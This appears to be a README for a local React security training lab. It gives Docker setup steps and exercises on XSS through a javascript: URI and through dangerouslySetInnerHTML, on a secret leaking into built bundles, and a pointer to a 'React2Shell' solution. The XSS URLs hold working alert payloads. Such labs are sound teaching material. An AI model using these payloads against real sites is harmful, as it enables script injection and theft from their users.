# React Security Lab (training)

## Setup
cp .env.example .env
docker compose up --build

Open: http://localhost:3000

## 1) XSS via javascript: URI (context matters)
Visit:
http://localhost:3000/link-xss?to=javascript:alert(document.domain)

## 2) XSS via dangerouslySetInnerHTML
Visit:
http://localhost:3000/html-xss?md=%3Cimg%20src%3Dx%20onerror%3Dalert(document.domain)%3E

## 3) Import graph leakage
Build already runs in Docker build step, but locally you can:
npm i
npm run build

Then search bundles in inspector for the secret

## 4) React2Shell
See the solution in that folder.
